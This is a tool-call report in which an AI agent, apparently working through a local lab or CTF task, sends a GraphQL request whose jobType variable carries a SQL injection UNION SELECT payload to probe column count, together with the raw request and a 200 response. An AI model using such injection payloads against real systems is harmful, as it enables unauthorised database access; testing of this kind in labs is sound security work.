# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2
- **Identifier**: union_4_columns
- **Call ID**: 3KfMFJmCIZbb5mVjidgKFiok9IM

## Parameters

Parameter generation took **27.90s**

### Raw AI Response

``````````
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "union_4_columns",
  "params": {
    "url": "http://127.0.0.1:32823/graphql/",
    "method": "POST",
    "content-type": "application/json",
    "redirect-times": 0,
    "timeout": 15,
    "show-request": "yes"
  }
}

<|TOOL_PARAM_body_qEEll|>
{"query":"query($t: String!) { jobs(jobType: $t) { __typename } }","variables":{"t":"1' UNION SELECT NULL, NULL, NULL, NULL--"}}
<|TOOL_PARAM_body_END_qEEll|>
``````````

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"query($t: String!) { jobs(jobType: $t) { __typename } }","variables":{"t":"1'' UNION SELECT NULL, NULL, NULL, NULL--"}}'
content-type: application/json
https: auto
method: POST
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32823/graphql/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32823/graphql/)
[info] request packet (360 bytes):
POST /graphql/ HTTP/1.1
Host: 127.0.0.1:32823
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 128

{"query":"query($t: String!) { jobs(jobType: $t) { __typename } }","variables":{"t":"1' UNION SELECT NULL, NULL, NULL, NULL--"}}
[info] remote 127.0.0.1:32823 is open
[info] dns: 154ns, connect: 210.308µs, server: 4.266295ms, total: 4.713349ms
[info] response: HTTP/1.1 200 OK (body size: 43)
[info] request packet [size:360] saved to /home/djx/yakit-projects/temp/http-request-3987584989.txt
[info] response packet [size:168] saved to /home/djx/yakit-projects/temp/http-response-1172131728.txt
[info] response packet (168 bytes):
HTTP/1.1 200 OK
date: Wed, 09 Dec 2026 02:14:55 GMT
server: uvicorn
content-type: application/json
Content-Length: 43

{"data": {"jobs": [{"__typename": "Job"}]}}
``````````

## STDERR

(empty)
